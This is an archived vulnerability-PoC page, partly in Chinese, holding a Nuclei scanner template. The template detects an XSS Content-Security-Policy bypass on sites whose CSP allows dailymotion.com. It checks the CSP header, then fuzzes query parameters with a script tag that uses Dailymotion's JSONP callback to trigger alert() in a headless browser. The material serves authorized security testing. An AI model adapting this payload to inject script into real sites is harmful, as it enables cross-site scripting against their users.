---
title: 'dailymotion-api-csp-bypass: Content-Security-Policy Bypass - Dailymotion API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: dailymotion api csp bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/dailymotion-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/N1Dugnv7DeSWQI8QqNDKTc0peeAkjepzX7nAPMVWml8nLlkzJ2T1Cq-AQKEA8WLyTg2KWxOWu_cMpsVIlC6eLPg1_hPiczc5ayyn6G7acbqSQ1LtyXjr8IA
references:
- https://s4e.io/tools/dailymotion-api-content-security-policy-bypass-scanner
- https://medium.com/@0xBl4ckR4v3n/breaking-dailymotion-a-private-video-access-control-bypass-part1-455ae1a50f09
- https://medium.com/@0xBl4ckR4v3n/breaking-dailymotion-a-private-video-access-control-bypass-part2-4a701fa49bb2
---

# dailymotion-api-csp-bypass: Content-Security-Policy Bypass - Dailymotion API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N1Dugnv7DeSWQI8QqNDKTc0peeAkjepzX7nAPMVWml8nLlkzJ2T1Cq-AQKEA8WLyTg2KWxOWu_cMpsVIlC6eLPg1_hPiczc5ayyn6G7acbqSQ1LtyXjr8IA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：dailymotion api csp bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: dailymotion-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Dailymotion API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,dailymotion-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "dailymotion.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: dailymotion_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.dailymotion.com/video/x5gv6be?callback=alert()"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "dailymotion_api_csp_xss == true"
# digest: 490a0046304402205e8c5ced07f6a8a073240f112b9a159e9c321102df50b4dd56ddfe777a5564d8022041dd95f652ac961240426caedd58ed89d4504b355926a5efa726c2f439c2ea37:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dailymotion-api-csp-bypass-content-security-policy-bypass-dailymotion-api.yaml`](../../pocs/2025/2025_dailymotion-api-csp-bypass-content-security-policy-bypass-dailymotion-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/dailymotion-api-csp-bypass.yaml
- https://s4e.io/tools/dailymotion-api-content-security-policy-bypass-scanner
- https://medium.com/@0xBl4ckR4v3n/breaking-dailymotion-a-private-video-access-control-bypass-part1-455ae1a50f09
- https://medium.com/@0xBl4ckR4v3n/breaking-dailymotion-a-private-video-access-control-bypass-part2-4a701fa49bb2
